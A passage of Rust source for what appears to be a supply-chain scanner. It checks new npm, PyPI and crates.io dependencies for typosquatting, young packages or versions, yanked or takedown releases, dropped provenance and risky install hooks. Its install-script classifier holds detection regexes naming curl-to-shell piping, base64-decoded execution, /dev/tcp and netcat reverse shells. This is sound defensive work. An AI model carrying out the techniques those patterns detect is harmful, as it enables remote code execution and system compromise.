use std::collections::{HashMap, HashSet};
use std::sync::{Arc, OnceLock};
use std::time::Duration;

use jiff::{SignedDuration, Timestamp};
use regex::Regex;
use reqwest::{Client, StatusCode};
use serde_json::{Value, json};
use tokio::sync::Semaphore;
use tokio::task::JoinSet;

use crate::finding::{CheckKind, Finding, Severity, Urgency};
use crate::inventory::{Component, Ecosystem};

pub const DEFAULT_NPM_REGISTRY_URL: &str = "https://registry.npmjs.org";
pub const DEFAULT_PYPI_URL: &str = "https://pypi.org";
pub const DEFAULT_CRATES_IO_URL: &str = "https://crates.io";
pub const DEFAULT_NEW_PACKAGE_DAYS: u64 = 14;
pub const DEFAULT_NEW_VERSION_HOURS: u64 = 48;

const DEFAULT_MAX_CONCURRENCY: usize = 8;
const DEFAULT_MAX_PACKAGES_PER_DIFF: usize = 60;
const NPM_INSTALL_HOOKS: &[&str] = &["preinstall", "install", "postinstall"];

/// Curated list of widely used / frequently typosquatted npm packages.
const POPULAR_NPM_PACKAGES: &[&str] = &[
    "@anthropic-ai/sdk",
    "@aws-sdk/client-s3",
    "@babel/core",
    "@modelcontextprotocol/sdk",
    "@nestjs/common",
    "@nestjs/core",
    "@prisma/client",
    "@reduxjs/toolkit",
    "@sentry/node",
    "@stripe/stripe-js",
    "@supabase/supabase-js",
    "@tanstack/react-query",
    "@trpc/server",
    "@vitejs/plugin-react",
    "anthropic",
    "apollo-server",
    "argon2",
    "astro",
    "autoprefixer",
    "aws-sdk",
    "axios",
    "babel-loader",
    "bcrypt",
    "bcryptjs",
    "body-parser",
    "bootstrap",
    "bullmq",
    "chalk",
    "cheerio",
    "chokidar",
    "classnames",
    "clsx",
    "colors",
    "commander",
    "compression",
    "concurrently",
    "cookie-parser",
    "core-js",
    "cross-env",
    "crypto-js",
    "cypress",
    "date-fns",
    "dayjs",
    "debug",
    "dompurify",
    "dotenv",
    "drizzle-orm",
    "esbuild",
    "eslint",
    "ethers",
    "event-stream",
    "execa",
    "express",
    "faker",
    "fastify",
    "firebase",
    "formik",
    "framer-motion",
    "fs-extra",
    "graphql",
    "handlebars",
    "helmet",
    "hono",
    "husky",
    "i18next",
    "immer",
    "inquirer",
    "ioredis",
    "js-yaml",
    "jsonwebtoken",
    "knex",
    "langchain",
    "lint-staged",
    "lodash",
    "lucide-react",
    "luxon",
    "marked",
    "minimist",
    "mocha",
    "moment",
    "mongoose",
    "multer",
    "mysql2",
    "nanoid",
    "next",
    "node-fetch",
    "nodemailer",
    "nodemon",
    "nuxt",
    "openai",
    "passport",
    "pino",
    "playwright",
    "postcss",
    "prettier",
    "prisma",
    "puppeteer",
    "react",
    "react-dom",
    "react-hook-form",
    "react-router",
    "react-router-dom",
    "redis",
    "redux",
    "rimraf",
    "rollup",
    "semver",
    "sequelize",
    "sharp",
    "socket.io",
    "solid-js",
    "sqlite3",
    "stripe",
    "styled-components",
    "supertest",
    "svelte",
    "swagger-ui-express",
    "tailwindcss",
    "three",
    "ts-node",
    "tsup",
    "turbo",
    "typeorm",
    "typescript",
    "ua-parser-js",
    "undici",
    "valibot",
    "viem",
    "vite",
    "vitest",
    "webpack",
    "winston",
    "yargs",
    "zustand",
];

/// Curated list of widely used / frequently typosquatted PyPI packages (PEP 503 normalized).
const POPULAR_PYPI_PACKAGES: &[&str] = &[
    "aiofiles",
    "aiohttp",
    "alembic",
    "ansible",
    "anthropic",
    "arrow",
    "attrs",
    "beautifulsoup4",
    "bcrypt",
    "black",
    "boto3",
    "botocore",
    "cattrs",
    "celery",
    "certifi",
    "charset-normalizer",
    "chromadb",
    "click",
    "colorama",
    "cryptography",
    "cython",
    "dask",
    "django",
    "djangorestframework",
    "docker",
    "duckdb",
    "fabric",
    "fastapi",
    "fastmcp",
    "flake8",
    "flask",
    "google-auth",
    "google-genai",
    "grpcio",
    "gunicorn",
    "httpx",
    "huggingface-hub",
    "ipython",
    "isort",
    "jinja2",
    "joblib",
    "jupyter",
    "keras",
    "kubernetes",
    "langchain",
    "langchain-community",
    "langchain-core",
    "langchain-openai",
    "langgraph",
    "litellm",
    "llama-index",
    "loguru",
    "matplotlib",
    "networkx",
    "numpy",
    "openai",
    "opencv-python",
    "openpyxl",
    "orjson",
    "packaging",
    "pandas",
    "paramiko",
    "passlib",
    "pendulum",
    "pillow",
    "playwright",
    "poetry",
    "polars",
    "protobuf",
    "psutil",
    "psycopg",
    "psycopg2",
    "psycopg2-binary",
    "pyarrow",
    "pydantic",
    "pydantic-settings",
    "pyjwt",
    "pylint",
    "pymongo",
    "pymysql",
    "pynacl",
    "pyopenssl",
    "pytest",
    "python-dateutil",
    "python-dotenv",
    "python-jose",
    "python-multipart",
    "pyyaml",
    "qdrant-client",
    "redis",
    "regex",
    "requests",
    "scikit-learn",
    "scipy",
    "scrapy",
    "seaborn",
    "selenium",
    "sentry-sdk",
    "setuptools",
    "shapely",
    "sqlalchemy",
    "sqlmodel",
    "starlette",
    "streamlit",
    "stripe",
    "sympy",
    "tabulate",
    "tenacity",
    "tensorflow",
    "tiktoken",
    "tomli",
    "torch",
    "torchvision",
    "tornado",
    "transformers",
    "twilio",
    "typer",
    "typing-extensions",
    "ujson",
    "urllib3",
    "uvicorn",
    "virtualenv",
    "websockets",
    "werkzeug",
    "wheel",
    "xgboost",
];

/// Curated list of widely used / frequently typosquatted crates.io crates (normalized with `-`).
const POPULAR_CRATES_PACKAGES: &[&str] = &[
    "actix-web",
    "aes-gcm",
    "ahash",
    "anyhow",
    "argon2",
    "async-openai",
    "async-std",
    "async-trait",
    "aws-config",
    "aws-sdk-s3",
    "base64",
    "bincode",
    "bitflags",
    "blake3",
    "bytes",
    "camino",
    "chacha20poly1305",
    "chrono",
    "clap-derive",
    "color-eyre",
    "colored",
    "config",
    "criterion",
    "crossbeam",
    "crossbeam-channel",
    "crossterm",
    "dashmap",
    "derive-more",
    "diesel",
    "dotenvy",
    "env-logger",
    "figment",
    "flate2",
    "futures",
    "futures-util",
    "hashbrown",
    "hmac",
    "hyper",
    "hyper-util",
    "ignore",
    "indexmap",
    "indicatif",
    "insta",
    "itertools",
    "jsonwebtoken",
    "lazy-static",
    "miette",
    "mockall",
    "num-bigint",
    "num-traits",
    "once-cell",
    "openssl",
    "ordered-float",
    "parking-lot",
    "percent-encoding",
    "petgraph",
    "pin-project",
    "polars",
    "pretty-assertions",
    "proc-macro2",
    "proptest",
    "prost",
    "quote",
    "ratatui",
    "rayon",
    "redis",
    "regex",
    "reqwest",
    "rmp-serde",
    "rocket",
    "rusqlite",
    "rustls",
    "sea-orm",
    "semver",
    "serde",
    "serde-json",
    "serde-yaml",
    "smallvec",
    "sqlx",
    "strum",
    "tempfile",
    "thiserror",
    "tokio",
    "tokio-stream",
    "tokio-tungstenite",
    "tokio-util",
    "tonic",
    "tower",
    "tower-http",
    "tracing",
    "tracing-subscriber",
    "tungstenite",
    "walkdir",
    "winnow",
    "wiremock",
    "zerocopy",
    "zeroize",
];

#[derive(Debug, Clone)]
pub struct PackageAgeConfig {
    pub npm_registry_url: Option<String>,
    pub pypi_url: Option<String>,
    pub crates_io_url: Option<String>,
    pub min_age_days: u64,
    pub min_version_age_hours: u64,
    pub timeout: Duration,
    pub max_concurrency: usize,
    pub max_packages: usize,
}

impl Default for PackageAgeConfig {
    fn default() -> Self {
        Self {
            npm_registry_url: Some(DEFAULT_NPM_REGISTRY_URL.to_string()),
            pypi_url: Some(DEFAULT_PYPI_URL.to_string()),
            crates_io_url: Some(DEFAULT_CRATES_IO_URL.to_string()),
            min_age_days: DEFAULT_NEW_PACKAGE_DAYS,
            min_version_age_hours: DEFAULT_NEW_VERSION_HOURS,
            timeout: Duration::from_secs(10),
            max_concurrency: DEFAULT_MAX_CONCURRENCY,
            max_packages: DEFAULT_MAX_PACKAGES_PER_DIFF,
        }
    }
}

#[derive(Debug, Default)]
pub struct PackageAgeResult {
    pub findings: Vec<Finding>,
    pub warnings: Vec<String>,
    pub network_errors: usize,
}

enum FetchOutcome {
    Json(Value, String),
    NotFound,
    Skipped,
    Error(String),
}

#[derive(Debug, Default)]
struct PackageMetadata {
    created_at: Option<Timestamp>,
    version_published_at: Option<Timestamp>,
    security_holding: Option<SecurityHoldingInfo>,
    yanked: Option<YankedInfo>,
    npm_install_scripts: Vec<(String, String)>,
    npm_prev_had_install_script: Option<bool>,
    npm_prev_version: Option<String>,
    npm_provenance_dropped_from: Option<String>,
}

#[derive(Debug, Clone)]
struct SecurityHoldingInfo {
    reason: String,
    latest_tag: Option<String>,
}

#[derive(Debug, Clone)]
struct YankedInfo {
    reason: Option<String>,
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum ScriptDanger {
    Critical,
    High,
    Standard,
}

#[derive(Debug, Clone, PartialEq, Eq)]
struct TyposquatMatch {
    target: &'static str,
    technique: &'static str,
    distance: usize,
}

/// Offline check that inspects newly added npm, PyPI, and crates.io packages for
/// typosquatting against a curated set of high-value popular packages.
pub fn check_typosquatting(added_packages: &[Component]) -> Vec<Finding> {
    let mut findings = Vec::new();
    let mut seen: HashSet<(Ecosystem, String)> = HashSet::new();

    for comp in added_packages {
        if !matches!(
            comp.ecosystem,
            Ecosystem::Npm | Ecosystem::PyPi | Ecosystem::CratesIo
        ) {
            continue;
        }
        let norm = normalize_package_name(comp.ecosystem, &comp.name);
        if !seen.insert((comp.ecosystem, norm)) {
            continue;
        }

        if let Some(m) = detect_typosquat(comp.ecosystem, &comp.name) {
            findings.push(Finding {
                rule_id: "supply-chain/typosquat-package".to_string(),
                check: CheckKind::SupplyChain,
                severity: Severity::High,
                urgency: Vec::new(),
                title: format!(
                    "Newly added {} package `{}` closely resembles popular package `{}` (typosquatting risk)",
                    comp.ecosystem.osv_name(),
                    comp.name,
                    m.target
                ),
                message: format!(
                    "Package `{}@{}` ({}) is suspiciously similar to popular package `{}` (match: {}, edit distance: {}). Typosquatted and AI-hallucinated lookalike packages are a primary vector for supply-chain malware.",
                    comp.name,
                    comp.version,
                    comp.ecosystem.osv_name(),
                    m.target,
                    m.technique,
                    m.distance
                ),
                path: comp.path.clone(),
                line: comp.line,
                column: None,
                remediation: Some(format!(
                    "Confirm whether `{}` was intended instead of `{}`. Verify the package's source repository and publisher before merging, or suppress `supply-chain/typosquat-package` in `.aegis.toml` if intentional.",
                    m.target, comp.name
                )),
                details: Some(json!({
                    "ecosystem": comp.ecosystem.osv_name(),
                    "package": comp.name,
                    "version": comp.version,
                    "similar_to": m.target,
                    "technique": m.technique,
                    "edit_distance": m.distance,
                })),
            });
        }
    }

    findings
}

/// Query public registry metadata (npm, PyPI, crates.io) for newly introduced packages
/// in a git diff to detect brand-new packages, freshly published versions, yanked or
/// security-holding takedowns, suspicious/newly introduced npm install scripts, and
/// npm OIDC provenance drops before `MAL-*` advisories exist.
pub async fn audit_new_packages(
    client: &Client,
    added_packages: &[Component],
    config: &PackageAgeConfig,
) -> PackageAgeResult {
    audit_diff_packages_at(
        client,
        added_packages,
        added_packages,
        config,
        Timestamp::now(),
    )
    .await
}

pub async fn audit_new_packages_at(
    client: &Client,
    added_packages: &[Component],
    config: &PackageAgeConfig,
    now: Timestamp,
) -> PackageAgeResult {
    audit_diff_packages_at(client, added_packages, added_packages, config, now).await
}

/// Audit registry metadata for a git diff, distinguishing brand-new packages
/// (`added_packages`, eligible for `supply-chain/new-package-age`) from all newly
/// added or upgraded package versions (`new_components`, eligible for version-age,
/// security-holding, yanked, npm install-script, and npm provenance-drop checks).
pub async fn audit_diff_packages(
    client: &Client,
    added_packages: &[Component],
    new_components: &[Component],
    config: &PackageAgeConfig,
) -> PackageAgeResult {
    audit_diff_packages_at(
        client,
        added_packages,
        new_components,
        config,
        Timestamp::now(),
    )
    .await
}

pub async fn audit_diff_packages_at(
    client: &Client,
    added_packages: &[Component],
    new_components: &[Component],
    config: &PackageAgeConfig,
    now: Timestamp,
) -> PackageAgeResult {
    let mut result = PackageAgeResult::default();
    if added_packages.is_empty() && new_components.is_empty() {
        return result;
    }

    let added_keys: HashSet<(Ecosystem, String)> = added_packages
        .iter()
        .filter(|c| registry_enabled(c.ecosystem, config))
        .map(|c| (c.ecosystem, normalize_package_name(c.ecosystem, &c.name)))
        .collect();

    // Group target components by (ecosystem, normalized_name) so each package is fetched once.
    let mut order: Vec<(Ecosystem, String)> = Vec::new();
    let mut grouped: HashMap<(Ecosystem, String), Vec<Component>> = HashMap::new();
    let mut seen_versions: HashSet<(Ecosystem, String, String)> = HashSet::new();

    for comp in added_packages.iter().chain(new_components.iter()) {
        if !registry_enabled(comp.ecosystem, config) {
            continue;
        }
        let norm = normalize_package_name(comp.ecosystem, &comp.name);
        let ver_key = (comp.ecosystem, norm.clone(), comp.version.clone());
        if !seen_versions.insert(ver_key) {
            continue;
        }
        let pkg_key = (comp.ecosystem, norm);
        if !grouped.contains_key(&pkg_key) {
            order.push(pkg_key.clone());
        }
        grouped.entry(pkg_key).or_default().push(comp.clone());
    }

    if order.is_empty() {
        return result;
    }

    let max_packages = config.max_packages.max(1);
    if order.len() > max_packages {
        result.warnings.push(format!(
            "registry metadata check capped at {max_packages} changed packages ({} total in diff)",
            order.len()
        ));
        order.truncate(max_packages);
    }

    let semaphore = Arc::new(Semaphore::new(config.max_concurrency.max(1)));
    let mut set = JoinSet::new();

    for pkg_key in order {
        let Some(comps) = grouped.remove(&pkg_key) else {
            continue;
        };
        let is_brand_new = added_keys.contains(&pkg_key);
        let sample = comps[0].clone();
        let sem = Arc::clone(&semaphore);
        let client = client.clone();
        let cfg = config.clone();
        set.spawn(async move {
            let _permit = sem.acquire_owned().await.ok();
            let outcome = fetch_package_metadata_json(&client, &sample, &cfg).await;
            (comps, is_brand_new, outcome)
        });
    }

    let pkg_age_threshold = (config.min_age_days > 0)
        .then(|| SignedDuration::from_hours((config.min_age_days as i64).saturating_mul(24)));
    let version_age_threshold = (config.min_version_age_hours > 0)
        .then(|| SignedDuration::from_hours(config.min_version_age_hours as i64));

    while let Some(joined) = set.join_next().await {
        let Ok((comps, is_brand_new, outcome)) = joined else {
            continue;
        };
        match outcome {
            FetchOutcome::Json(body, registry_url) => {
                let mut emitted_new_pkg_age = false;
                for comp in comps {
                    let meta = extract_metadata(&body, comp.ecosystem, &comp.version);

                    // 1. npm `0.0.1-security` / security holding package takedown (Critical + MALWARE)
                    if let Some(holding) = &meta.security_holding {
                        result.findings.push(Finding {
                            rule_id: "supply-chain/security-holding-package".to_string(),
                            check: CheckKind::SupplyChain,
                            severity: Severity::Critical,
                            urgency: vec![Urgency::Malware],
                            title: format!(
                                "{} package `{}` is a registry security holding package (malware takedown)",
                                comp.ecosystem.osv_name(),
                                comp.name
                            ),
                            message: format!(
                                "Package `{}@{}` ({}) matches a registry security holding stub ({}). Registries replace packages with `0.0.1-security` holding stubs after removing malicious or hijacked releases.",
                                comp.name,
                                comp.version,
                                comp.ecosystem.osv_name(),
                                holding.reason
                            ),
                            path: comp.path.clone(),
                            line: comp.line,
                            column: None,
                            remediation: Some(format!(
                                "Remove `{}` immediately, audit your lockfile and build logs for compromise, and rotate credentials exposed to any environment where it was installed.",
                                comp.name
                            )),
                            details: Some(json!({
                                "ecosystem": comp.ecosystem.osv_name(),
                                "package": comp.name,
                                "version": comp.version,
                                "reason": holding.reason,
                                "latest_tag": holding.latest_tag,
                                "registry_url": registry_url,
                            })),
                        });
                    }

                    // 2. Yanked PyPI / crates.io version
                    if let Some(yanked) = &meta.yanked {
                        let (severity, urgency) = classify_yank_severity(yanked.reason.as_deref());
                        let reason_suffix = match yanked.reason.as_deref() {
                            Some(r) if !r.trim().is_empty() => {
                                format!(" (reason: \"{}\")", r.trim())
                            }
                            _ => String::new(),
                        };
                        result.findings.push(Finding {
                            rule_id: "supply-chain/yanked-package".to_string(),
                            check: CheckKind::SupplyChain,
                            severity,
                            urgency,
                            title: format!(
                                "{} package `{}@{}` has been yanked from the registry",
                                comp.ecosystem.osv_name(),
                                comp.name,
                                comp.version
                            ),
                            message: format!(
                                "Version `{}` of {} package `{}` is marked as yanked on the registry{reason_suffix}. Yanked releases often indicate critical bugs, security vulnerabilities, or compromised publishes.",
                                comp.version,
                                comp.ecosystem.osv_name(),
                                comp.name
                            ),
                            path: comp.path.clone(),
                            line: comp.line,
                            column: None,
                            remediation: Some(format!(
                                "Upgrade or pin `{}` to a non-yanked release before merging.",
                                comp.name
                            )),
                            details: Some(json!({
                                "ecosystem": comp.ecosystem.osv_name(),
                                "package": comp.name,
                                "version": comp.version,
                                "yanked": true,
                                "yanked_reason": yanked.reason,
                                "registry_url": registry_url,
                            })),
                        });
                    }

                    // 3. npm provenance drop (previous release had Sigstore/OIDC attestations, target does not)
                    if let Some(prev_attested) = &meta.npm_provenance_dropped_from {
                        result.findings.push(Finding {
                            rule_id: "supply-chain/npm-provenance-dropped".to_string(),
                            check: CheckKind::SupplyChain,
                            severity: Severity::High,
                            urgency: Vec::new(),
                            title: format!(
                                "npm package `{}@{}` dropped Sigstore/OIDC provenance attestation",
                                comp.name, comp.version
                            ),
                            message: format!(
                                "npm package `{}@{}` was published without `dist.attestations` provenance, whereas earlier release `{}` included cryptographic OIDC build provenance. A sudden provenance drop is a strong indicator of a stolen npm token or out-of-band account takeover.",
                                comp.name, comp.version, prev_attested
                            ),
                            path: comp.path.clone(),
                            line: comp.line,
                            column: None,
                            remediation: Some(format!(
                                "Verify whether the maintainers intentionally disabled npm provenance for `{}@{}` by inspecting its release notes and GitHub Actions release history before merging.",
                                comp.name, comp.version
                            )),
                            details: Some(json!({
                                "ecosystem": comp.ecosystem.osv_name(),
                                "package": comp.name,
                                "version": comp.version,
                                "previous_attested_version": prev_attested,
                                "registry_url": registry_url,
                            })),
                        });
                    }

                    // 4. Brand-new package age check (only for packages newly added to the repo)
                    let mut flagged_brand_new_pkg = false;
                    let is_young_package = if let (Some(created_at), Some(threshold)) =
                        (meta.created_at, pkg_age_threshold)
                    {
                        now.duration_since(created_at) < threshold
                    } else {
                        false
                    };

                    if is_brand_new
                        && !emitted_new_pkg_age
                        && is_young_package
                        && let Some(created_at) = meta.created_at
                    {
                        let age = now.duration_since(created_at);
                        let age_hours = age.as_hours().max(0);
                        let age_days = age_hours / 24;
                        let age_desc = format_age_desc(age_hours);

                        result.findings.push(Finding {
                            rule_id: "supply-chain/new-package-age".to_string(),
                            check: CheckKind::SupplyChain,
                            severity: Severity::Medium,
                            urgency: Vec::new(),
                            title: format!(
                                "Newly added {} package `{}` is only {age_desc} (slopsquatting risk)",
                                comp.ecosystem.osv_name(),
                                comp.name
                            ),
                            message: format!(
                                "Package `{}@{}` ({}) was first published on {} ({age_desc}, below the {}-day threshold). Newly created packages are a common vector for AI slopsquatting and typosquatting before malware advisories exist.",
                                comp.name,
                                comp.version,
                                comp.ecosystem.osv_name(),
                                created_at,
                                config.min_age_days
                            ),
                            path: comp.path.clone(),
                            line: comp.line,
                            column: None,
                            remediation: Some(format!(
                                "Verify `{}`'s publisher, source repository, and download history before merging. If intentional, suppress `supply-chain/new-package-age` for this package in `.aegis.toml`.",
                                comp.name
                            )),
                            details: Some(json!({
                                "ecosystem": comp.ecosystem.osv_name(),
                                "package": comp.name,
                                "version": comp.version,
                                "created_at": created_at.to_string(),
                                "age_days": age_days,
                                "age_hours": age_hours,
                                "threshold_days": config.min_age_days,
                                "registry_url": registry_url,
                            })),
                        });
                        flagged_brand_new_pkg = true;
                        emitted_new_pkg_age = true;
                    }

                    // 5. Freshly published version age check (catches hijacked mature packages & 0-hour releases)
                    let is_fresh_version = if let (Some(published_at), Some(threshold)) =
                        (meta.version_published_at, version_age_threshold)
                    {
                        now.duration_since(published_at) < threshold
                    } else {
                        false
                    };

                    if !flagged_brand_new_pkg
                        && is_fresh_version
                        && let Some(published_at) = meta.version_published_at
                    {
                        let age = now.duration_since(published_at);
                        let age_hours = age.as_hours().max(0);
                        let age_desc = format_age_desc(age_hours);

                        result.findings.push(Finding {
                            rule_id: "supply-chain/new-version-age".to_string(),
                            check: CheckKind::SupplyChain,
                            severity: Severity::Medium,
                            urgency: Vec::new(),
                            title: format!(
                                "{} version `{}@{}` was published only {age_desc} (cooldown risk)",
                                comp.ecosystem.osv_name(),
                                comp.name,
                                comp.version
                            ),
                            message: format!(
                                "Version `{}` of {} package `{}` was published on {} ({age_desc}, below the {}-hour cooldown threshold). Waiting for a release cooldown reduces exposure to freshly hijacked packages and zero-hour supply-chain attacks before advisories are published.",
                                comp.version,
                                comp.ecosystem.osv_name(),
                                comp.name,
                                published_at,
                                config.min_version_age_hours
                            ),
                            path: comp.path.clone(),
                            line: comp.line,
                            column: None,
                            remediation: Some(format!(
                                "Inspect the changelog and diff for `{}@{}` (or wait until it passes the {}-hour cooldown). Suppress `supply-chain/new-version-age` in `.aegis.toml` if verified.",
                                comp.name, comp.version, config.min_version_age_hours
                            )),
                            details: Some(json!({
                                "ecosystem": comp.ecosystem.osv_name(),
                                "package": comp.name,
                                "version": comp.version,
                                "version_published_at": published_at.to_string(),
                                "age_hours": age_hours,
                                "threshold_hours": config.min_version_age_hours,
                                "registry_url": registry_url,
                            })),
                        });
                    }

                    // 6. npm preinstall/install/postinstall script inspection from registry metadata
                    if !meta.npm_install_scripts.is_empty()
                        && let Some(finding) = evaluate_npm_install_scripts(
                            &comp,
                            &meta,
                            is_brand_new && is_young_package,
                            is_fresh_version,
                            &registry_url,
                        )
                    {
                        result.findings.push(finding);
                    }
                }
            }
            FetchOutcome::NotFound | FetchOutcome::Skipped => {}
            FetchOutcome::Error(err) => {
                result.warnings.push(err);
                result.network_errors += 1;
            }
        }
    }

    result
}

fn format_age_desc(age_hours: i64) -> String {
    let age_days = age_hours / 24;
    if age_days >= 1 {
        format!(
            "{age_days} {} old",
            if age_days == 1 { "day" } else { "days" }
        )
    } else {
        format!(
            "{age_hours} {} old",
            if age_hours == 1 { "hour" } else { "hours" }
        )
    }
}

fn evaluate_npm_install_scripts(
    comp: &Component,
    meta: &PackageMetadata,
    is_young_new_package: bool,
    is_fresh_version: bool,
    registry_url: &str,
) -> Option<Finding> {
    let mut worst_danger = ScriptDanger::Standard;
    for (_, cmd) in &meta.npm_install_scripts {
        let d = classify_npm_install_script(cmd);
        worst_danger = match (worst_danger, d) {
            (ScriptDanger::Critical, _) | (_, ScriptDanger::Critical) => ScriptDanger::Critical,
            (ScriptDanger::High, _) | (_, ScriptDanger::High) => ScriptDanger::High,
            _ => ScriptDanger::Standard,
        };
    }

    let newly_introduced_hook = meta.npm_prev_had_install_script == Some(false);

    let (severity, trigger_reason) = match worst_danger {
        ScriptDanger::Critical => (
            Severity::Critical,
            "contains piped remote script execution or reverse-shell command",
        ),
        ScriptDanger::High => (
            Severity::High,
            "contains suspicious shell download, inline execution, or obfuscated command",
        ),
        ScriptDanger::Standard if newly_introduced_hook => (
            Severity::High,
            "newly introduced an install lifecycle hook not present in the previous release",
        ),
        ScriptDanger::Standard if is_young_new_package || is_fresh_version => (
            Severity::Medium,
            "runs an install lifecycle hook on a brand-new package or freshly published version",
        ),
        // Mature package whose previous release already had a benign install hook (e.g. esbuild/sharp).
        ScriptDanger::Standard => return None,
    };

    let hook_names: Vec<&str> = meta
        .npm_install_scripts
        .iter()
        .map(|(k, _)| k.as_str())
        .collect();
    let script_summary: Vec<String> = meta
        .npm_install_scripts
        .iter()
        .map(|(k, v)| format!("{k}=\"{}\"", truncate_preview(v, 120)))
        .collect();

    let prev_note = if newly_introduced_hook {
        match meta.npm_prev_version.as_deref() {
            Some(prev) => format!(" Previous release `{prev}` had no install hooks."),
            None => String::new(),
        }
    } else {
        String::new()
    };

    Some(Finding {
        rule_id: "supply-chain/npm-install-script".to_string(),
        check: CheckKind::SupplyChain,
        severity,
        urgency: Vec::new(),
        title: format!(
            "npm package `{}@{}` {trigger_reason} ({})",
            comp.name,
            comp.version,
            hook_names.join(", ")
        ),
        message: format!(
            "npm registry metadata for `{}@{}` defines install lifecycle script(s) [{}] and {trigger_reason}.{prev_note} Install hooks execute automatically during `npm install` and are the primary execution vector for npm supply-chain malware.",
            comp.name,
            comp.version,
            script_summary.join("; ")
        ),
        path: comp.path.clone(),
        line: comp.line,
        column: None,
        remediation: Some(format!(
            "Audit the install script and published tarball of `{}@{}` before allowing installation (or run npm with `--ignore-scripts`). Suppress `supply-chain/npm-install-script` in `.aegis.toml` if verified.",
            comp.name, comp.version
        )),
        details: Some(json!({
            "ecosystem": comp.ecosystem.osv_name(),
            "package": comp.name,
            "version": comp.version,
            "hooks": meta.npm_install_scripts.iter().map(|(k, v)| json!({ "hook": k, "command": v })).collect::<Vec<_>>(),
            "newly_introduced": newly_introduced_hook,
            "previous_version": meta.npm_prev_version,
            "registry_url": registry_url,
        })),
    })
}

fn truncate_preview(raw: &str, max_chars: usize) -> String {
    let trimmed = raw.trim();
    if trimmed.chars().count() <= max_chars {
        trimmed.to_string()
    } else {
        let prefix: String = trimmed.chars().take(max_chars).collect();
        format!("{prefix}...")
    }
}

fn classify_npm_install_script(cmd: &str) -> ScriptDanger {
    static CRITICAL_RE: OnceLock<Regex> = OnceLock::new();
    static HIGH_RE: OnceLock<Regex> = OnceLock::new();

    let critical = CRITICAL_RE.get_or_init(|| {
        Regex::new(
            r"(?i)(?:\b(?:curl|wget)\b[^|;&\n]*\|\s*(?:ba|z|da|a)?sh\b|\bbase64\s+(?:-d|--decode)\b[^|;&\n]*\|\s*(?:ba|z|da|a)?sh\b|/dev/tcp/\d)",
        )
        .expect("valid critical install-script regex")
    });
    if critical.is_match(cmd) {
        return ScriptDanger::Critical;
    }

    let high = HIGH_RE.get_or_init(|| {
        Regex::new(
            r"(?i)(?:\b(?:curl|wget|powershell|pwsh|invoke-webrequest|iwr|certutil|bitsadmin|ncat)\b|\bnc\s+-[a-z]*e\b|\b(?:ba)?sh\s+-c\b|\bnode\s+(?:-e|--eval)\b|\bpython[23]?\s+-c\b|\bbase64\b|\bchmod\s+\+x\b|\beval\s*\(|Buffer\.from\s*\([^)]*base64)",
        )
        .expect("valid high install-script regex")
    });
    if high.is_match(cmd) {
        return ScriptDanger::High;
    }

    ScriptDanger::Standard
}

fn classify_yank_severity(reason: Option<&str>) -> (Severity, Vec<Urgency>) {
    let Some(raw) = reason else {
        return (Severity::Medium, Vec::new());
    };
    let lower = raw.to_ascii_lowercase();
    if [
        "malware",
        "malicious",
        "compromis",
        "backdoor",
        "trojan",
        "hijack",
        "stealer",
        "typosquat",
    ]
    .iter()
    .any(|kw| lower.contains(kw))
    {
        return (Severity::Critical, vec![Urgency::Malware]);
    }
    if [
        "security",
        "cve-",
        "ghsa-",
        "rustsec-",
        "vulnerab",
        "exploit",
        "unsound",
        "rce",
        "xss",
        "injection",
        "credential",
        "secret",
        "leak",
    ]
    .iter()
    .any(|kw| lower.contains(kw))
    {
        return (Severity::High, Vec::new());
    }
    (Severity::Medium, Vec::new())
}

fn registry_enabled(ecosystem: Ecosystem, config: &PackageAgeConfig) -> bool {
    match ecosystem {
        Ecosystem::Npm => config.npm_registry_url.is_some(),
        Ecosystem::PyPi => config.pypi_url.is_some(),
        Ecosystem::CratesIo => config.crates_io_url.is_some(),
        Ecosystem::Go | Ecosystem::GitHubActions => false,
    }
}

pub fn normalize_package_name(ecosystem: Ecosystem, name: &str) -> String {
    match ecosystem {
        Ecosystem::PyPi => {
            // PEP 503 normalization: lowercase and collapse runs of [-_.] to '-'.
            let mut out = String::with_capacity(name.len());
            let mut prev_sep = false;
            for c in name.trim().chars() {
                if matches!(c, '-' | '_' | '.') {
                    if !prev_sep {
                        out.push('-');
                        prev_sep = true;
                    }
                } else {
                    out.push(c.to_ascii_lowercase());
                    prev_sep = false;
                }
            }
            out
        }
        Ecosystem::CratesIo => name.trim().to_ascii_lowercase().replace('_', "-"),
        Ecosystem::Npm | Ecosystem::Go | Ecosystem::GitHubActions => name.trim().to_string(),
    }
}

async fn fetch_package_metadata_json(
    client: &Client,
    comp: &Component,
    config: &PackageAgeConfig,
) -> FetchOutcome {
    let (url, registry_label) = match comp.ecosystem {
        Ecosystem::Npm => {
            let Some(base) = config.npm_registry_url.as_deref() else {
                return FetchOutcome::Skipped;
            };
            let encoded = encode_npm_name(&comp.name);
            (format!("{}/{}", base.trim_end_matches('/'), encoded), "npm")
        }
        Ecosystem::PyPi => {
            let Some(base) = config.pypi_url.as_deref() else {
                return FetchOutcome::Skipped;
            };
            (
                format!("{}/pypi/{}/json", base.trim_end_matches('/'), comp.name),
                "PyPI",
            )
        }
        Ecosystem::CratesIo => {
            let Some(base) = config.crates_io_url.as_deref() else {
                return FetchOutcome::Skipped;
            };
            (
                format!("{}/api/v1/crates/{}", base.trim_end_matches('/'), comp.name),
                "crates.io",
            )
        }
        Ecosystem::Go | Ecosystem::GitHubActions => return FetchOutcome::Skipped,
    };

    let resp = match client
        .get(&url)
        .header(reqwest::header::ACCEPT, "application/json")
        .send()
        .await
    {
        Ok(r) => r,
        Err(err) => {
            return FetchOutcome::Error(format!(
                "{registry_label} metadata lookup failed for `{}`: {err}",
                comp.name
            ));
        }
    };

    let status = resp.status();
    if status == StatusCode::NOT_FOUND {
        // Private/internal packages routinely 404 on public registries — ignore silently.
        return FetchOutcome::NotFound;
    }
    if !status.is_success() {
        return FetchOutcome::Error(format!(
            "{registry_label} metadata lookup for `{}` returned HTTP {status}",
            comp.name
        ));
    }

    match resp.json::<Value>().await {
        Ok(body) => FetchOutcome::Json(body, url),
        Err(err) => FetchOutcome::Error(format!(
            "failed to decode {registry_label} metadata for `{}`: {err}",
            comp.name
        )),
    }
}

fn encode_npm_name(name: &str) -> String {
    name.replace('/', "%2F")
}

fn extract_metadata(body: &Value, ecosystem: Ecosystem, version: &str) -> PackageMetadata {
    match ecosystem {
        Ecosystem::Npm => extract_npm_metadata(body, version),
